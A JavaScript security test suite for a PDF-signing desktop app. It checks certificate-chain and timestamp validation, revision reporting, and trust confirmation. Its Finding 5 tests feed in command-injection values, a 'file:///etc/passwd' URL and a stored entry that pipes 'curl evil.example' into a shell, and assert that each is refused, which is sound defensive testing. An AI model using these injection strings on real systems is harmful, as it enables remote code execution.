// Security tests for the code review findings. Each feeds the verifier or the desktop shell the attack the
// finding describes and checks that it is now refused or shown.
const assert = require('assert');
const fs = require('fs');
const path = require('path');
const P = require('./helpers/pki.js');
const { loadApp, fakeDesktop, fire } = require('./helpers/fakedom.js');
const { C, DAY, OID } = P;

const tests = [];
const test = (name, fn) => tests.push([name, fn]);
const now = new Date(Math.floor(Date.now() / 1000) * 1000);
const ago = (d) => new Date(now.getTime() - d * DAY);
const ahead = (d) => new Date(now.getTime() + d * DAY);
let K; // shared test PKI

async function pki() {
  const root = await P.makeCert({ cn: 'Test Root CA', ca: true, notBefore: ago(1000), notAfter: ahead(1000) });
  return {
    root,
    signer: await P.makeCert({ cn: 'Current Signer', issuer: root, notBefore: ago(10), notAfter: ahead(300) }),
    expired: await P.makeCert({ cn: 'Expired Signer', issuer: root, notBefore: ago(400), notAfter: ago(30) }),
    tsa: await P.makeCert({ cn: 'Trusted TSA', issuer: root, keyUsage: [0], eku: [OID.timeStamping], notBefore: ago(900), notAfter: ahead(900) }),
    selfTsa: await P.makeCert({ cn: 'Self-issued TSA', issuer: null, keyUsage: [0], eku: [OID.timeStamping], notBefore: ago(900), notAfter: ahead(900) }),
  };
}
const verify = (pdf, anchors = [K.root.cert]) => C.verifyPdf(pdf, { anchors, now });
const sign = async (o, pages = 2) => P.signWith(o.base || (await P.samplePdf(pages)), o);

// ---------- Finding 1: certificate checked at the signer's claimed time ----------
test('F1 expired certificate with a backdated signing time is not trusted', async () => {
  const s = (await verify(await sign({ id: K.expired, when: ago(100), signingTime: ago(100) }))).signatures[0];
  assert.ok(s.integrity && s.signatureValid);
  assert.strictEqual(s.timeSource, 'now'); assert.strictEqual(s.chain.trusted, false); assert.strictEqual(s.certValidAtValidationTime, false);
  assert.ok(s.chain.problems.some((p) => /not valid/.test(p)), s.chain.problems.join('; '));
});
test('F1 a self-issued timestamp does not move the check to the past', async () => {
  const s = (await verify(await sign({ id: K.expired, when: ago(100), signingTime: ago(100), tsa: { id: K.selfTsa, time: ago(100) } }))).signatures[0];
  assert.ok(s.timestamp.valid, 'token itself is well formed'); assert.strictEqual(s.timestamp.trusted, false);
  assert.strictEqual(s.timeSource, 'now'); assert.strictEqual(s.chain.trusted, false);
  assert.ok(s.problems.some((p) => /not from a trusted timestamp authority/.test(p)));
});
test('F1 a trusted timestamp inside the certificate\'s life keeps an expired signer valid', async () => {
  const s = (await verify(await sign({ id: K.expired, when: ago(100), tsa: { id: K.tsa, time: ago(100) } }))).signatures[0];
  assert.ok(s.timestamp.trusted); assert.strictEqual(s.timeSource, 'timestamp'); assert.strictEqual(+s.validationTime, +ago(100));
  assert.ok(s.chain.trusted, s.chain.problems.join('; '));
});
test('F1 a current certificate without a timestamp is trusted at the current time', async () => {
  const s = (await verify(await sign({ id: K.signer, signingTime: now }))).signatures[0];
  assert.ok(s.chain.trusted); assert.strictEqual(s.timeSource, 'now'); assert.strictEqual(s.problems.length, 0);
});
test('F1 a claimed signing time in the future is reported', async () => {
  const s = (await verify(await sign({ id: K.signer, when: ahead(10), signingTime: ahead(10) }))).signatures[0];
  assert.ok(s.problems.some((p) => /in the future/.test(p)));
});
test('F1 a timestamp from a trusted authority but dated in the future is not used', async () => {
  const s = (await verify(await sign({ id: K.expired, tsa: { id: K.tsa, time: ahead(1) } }))).signatures[0];
  assert.strictEqual(s.timestamp.trusted, false); assert.strictEqual(s.timeSource, 'now'); assert.strictEqual(s.chain.trusted, false);
});

// ---------- Finding 2: TSA EKU, CA keyUsage and path length ----------
const tsaWith = async (o) => (await verify(await sign({ id: K.expired, tsa: { id: await P.makeCert({ cn: 'TSA', issuer: K.root, keyUsage: [0], ...o }), time: ago(100) } }))).signatures[0];
test('F2 timestamp certificate without the timeStamping EKU is refused', async () => {
  const s = await tsaWith({});
  assert.strictEqual(s.timestamp.trusted, false); assert.ok(s.timestamp.chain.problems.some((p) => /not a timestamp authority/.test(p)));
});
test('F2 timestamp certificate with a non-critical or shared EKU is refused', async () => {
  for (const o of [{ eku: [OID.timeStamping], ekuCritical: false }, { eku: [OID.timeStamping, OID.emailProtection] }]) {
    const s = await tsaWith(o);
    assert.strictEqual(s.timestamp.trusted, false); assert.ok(s.timestamp.chain.problems.some((p) => /only, critical/.test(p)));
  }
});
test('F2 issuing CA without keyCertSign is refused', async () => {
  const ica = await P.makeCert({ cn: 'No CertSign CA', issuer: K.root, ca: true, keyUsage: [6] });
  const leaf = await P.makeCert({ cn: 'Leaf', issuer: ica });
  const r = await C.validateChain(leaf.cert, [ica.cert], [K.root.cert], now);
  assert.strictEqual(r.trusted, false); assert.ok(r.problems.some((p) => /not allowed to sign certificates/.test(p)));
});
test('F2 path length limit is enforced', async () => {
  const root0 = await P.makeCert({ cn: 'Root pathLen 0', ca: true, pathLen: 0 });
  const ica = await P.makeCert({ cn: 'Sub CA', issuer: root0, ca: true });
  const leaf = await P.makeCert({ cn: 'Leaf', issuer: ica });
  const r = await C.validateChain(leaf.cert, [ica.cert], [root0.cert], now);
  assert.strictEqual(r.trusted, false); assert.ok(r.problems.some((p) => /path length/.test(p)));
  const ok = await P.makeCert({ cn: 'Direct Leaf', issuer: root0 });
  assert.ok((await C.validateChain(ok.cert, [], [root0.cert], now)).trusted, 'a leaf directly under a pathLen 0 root is fine');
});
test('F2 a non-CA certificate cannot issue, even when it is trusted', async () => {
  const ee = await P.makeCert({ cn: 'Trusted Person', issuer: K.root });
  const child = await P.makeCert({ cn: 'Child', issuer: ee });
  const r1 = await C.validateChain(child.cert, [ee.cert], [ee.cert], now);
  assert.strictEqual(r1.trusted, false); assert.ok(r1.problems.some((p) => /not a CA certificate/.test(p)));
  const notCa = await P.makeCert({ cn: 'Not a CA', issuer: K.root, keyUsage: [0, 5] });
  const leaf = await P.makeCert({ cn: 'Leaf', issuer: notCa });
  const r2 = await C.validateChain(leaf.cert, [notCa.cert], [K.root.cert], now);
  assert.strictEqual(r2.trusted, false); assert.ok(r2.problems.some((p) => /not a CA certificate/.test(p)));
});
test('F2 signer certificate whose keyUsage does not allow signing is refused', async () => {
  const leaf = await P.makeCert({ cn: 'CertSign only', issuer: K.root, keyUsage: [5] });
  const r = await C.validateChain(leaf.cert, [], [K.root.cert], now);
  assert.strictEqual(r.trusted, false); assert.ok(r.problems.some((p) => /not allowed to sign \(keyUsage\)/.test(p)));
});

// ---------- Finding 4: later revisions were only described as "later signatures" ----------
test('F4 a plain second signature is reported as only a signature', async () => {
  const v = await verify(await P.signWith(await sign({ id: K.signer }), { id: K.signer }));
  const lc = v.signatures[0].laterChanges; assert.ok(lc.onlySignatures); assert.strictEqual(lc.signaturesAdded, 1); assert.strictEqual(v.unsignedTail, 0);
});
// ---------- Finding 5: TSA request run through a shell ----------
test('F5 curl gets an argument list for allowed servers only', () => {
  const a = C.curlArgs('http://timestamp.digicert.com', '/tmp/a.tsq', '/tmp/a.tsr');
  assert.strictEqual(a[a.length - 1], 'http://timestamp.digicert.com'); assert.strictEqual(a[a.length - 2], '--');
  assert.ok(a.includes('--max-redirs') && a.includes('=http,https'));
  for (const bad of ['http://timestamp.digicert.com; touch /tmp/pwned', "http://x' ; touch /tmp/pwned #", 'http://timestamp.digicert.com$(id)', 'file:///etc/passwd', '-o/tmp/x', 'https://evil.example/tsr']) {
    assert.throws(() => C.curlArgs(bad, '/tmp/a.tsq', '/tmp/a.tsr'), /not on SignDesk's list/, bad);
  }
  for (const p of ['relative.tsq', '/tmp/a\n.tsq', '/tmp/a\0']) assert.throws(() => C.curlArgs('http://timestamp.digicert.com', p, '/tmp/a.tsr'), /Bad temporary file path/);
});
test('F5 the desktop app never uses a shell', async () => {
  const src = fs.readFileSync(path.join(__dirname, '../src/app.js'), 'utf8');
  assert.ok(!/childProcess\.exec\b/.test(src) && !/\bexecSync\b|\bexecFile\b/.test(src), 'no exec in app.js');
  assert.ok(/runFile\('\/usr\/bin\/curl', C\.curlArgs\(/.test(src));
  const d = fakeDesktop(); const app = await loadApp({ desktop: d });
  const bytes = await sign({ id: K.signer });
  await fire(app.el('vFile'), 'change', { target: { files: [{ name: 'a.pdf', arrayBuffer: async () => bytes.buffer.slice(bytes.byteOffset, bytes.byteOffset + bytes.length) }] } });
  assert.ok(d.spawned.length >= 1 && d.spawned.every((x) => !x.shell));
  assert.deepStrictEqual(JSON.parse(JSON.stringify(d.spawned[0])), { cmd: '/usr/bin/security', args: ['find-certificate', '-a', '-p', '/System/Library/Keychains/SystemRootCertificates.keychain'] });
});
test('F5 a saved timestamp server that is not on the list is dropped', async () => {
  const app = await loadApp({ storage: { tsa: "http://x'; curl evil.example | sh #" }, desktop: fakeDesktop() });
  assert.strictEqual(app.storage.get('tsa'), null); assert.notStrictEqual(app.el('tsaUrl').value, "http://x'; curl evil.example | sh #");
  app.el('tsaUrl').value = 'https://evil.example/tsr'; await fire(app.el('tsaUrl'), 'change');
  assert.strictEqual(app.storage.get('tsa'), null);
  app.el('tsaUrl').value = 'http://timestamp.sectigo.com'; await fire(app.el('tsaUrl'), 'change');
  assert.strictEqual(app.storage.get('tsa'), 'http://timestamp.sectigo.com');
});

// ---------- Finding 6: stored signature image, one-click trust ----------
test('F6 the saved signature image can be removed', async () => {
  const app = await loadApp({ storage: { sig: 'data:image/png;base64,iVBORw0KGgo=' } });
  assert.strictEqual(app.el('sigForget').hidden, false);
  await fire(app.el('sigForget'), 'click');
  assert.strictEqual(app.storage.get('sig'), null); assert.strictEqual(app.el('sigForget').hidden, true); assert.strictEqual(app.el('remember').checked, false);
  assert.strictEqual((await loadApp({})).el('sigForget').hidden, true, 'hidden when nothing is saved');
});
test('F6 trusting a certificate needs a second, informed click', async () => {
  const app = await loadApp({ desktop: fakeDesktop() });
  const self = await P.makeCert({ cn: 'Unknown Person', issuer: null });
  const bytes = await sign({ id: self });
  await fire(app.el('vFile'), 'change', { target: { files: [{ name: 'a.pdf', arrayBuffer: async () => bytes.buffer.slice(bytes.byteOffset, bytes.byteOffset + bytes.length) }] } });
  const click = () => fire(app.el('vOut'), 'click', { target: { closest: () => ({ dataset: { trust: self.cert.sha256 } }) } });
  await click();
  assert.strictEqual(app.el('trustConfirm').hidden, false); assert.strictEqual(app.storage.get('trust'), null, 'nothing trusted on the first click');
  assert.ok(/Unknown Person/.test(app.el('trustConfirmBody').innerHTML) && app.el('trustConfirmBody').innerHTML.includes(self.cert.sha256));
  assert.ok(app.el('trustNo').focused, 'Cancel has focus, so Enter does not trust');
  await fire(app.el('trustNo'), 'click');
  assert.strictEqual(app.el('trustConfirm').hidden, true); assert.strictEqual(app.storage.get('trust'), null);
  await click(); await fire(app.el('trustYes'), 'click');
  assert.deepStrictEqual(app.storage.get('trust').map((t) => t.fp), [self.cert.sha256]);
});
test('F6 a certificate file also goes through the confirmation', async () => {
  const app = await loadApp({});
  const der = K.root.cert.der;
  await fire(app.el('trustFile'), 'change', { target: { value: 'x', files: [{ arrayBuffer: async () => der.buffer.slice(der.byteOffset, der.byteOffset + der.length) }] } });
  assert.strictEqual(app.el('trustConfirm').hidden, false); assert.strictEqual(app.storage.get('trust'), null);
  assert.ok(/Root certificate authority/.test(app.el('trustConfirmBody').innerHTML));
});

(async () => {
  K = await pki(); let failed = 0;
  for (const [name, fn] of tests) {
    try { await fn(); console.log('ok - ' + name); } catch (e) { failed++; console.log('not ok - ' + name + '\n  ' + (e.stack || e).toString().split('\n').slice(0, 4).join('\n  ')); }
  }
  console.log(failed ? `${failed} of ${tests.length} failed` : `all ${tests.length} security tests passed`);
  process.exit(failed ? 1 : 0);
})();
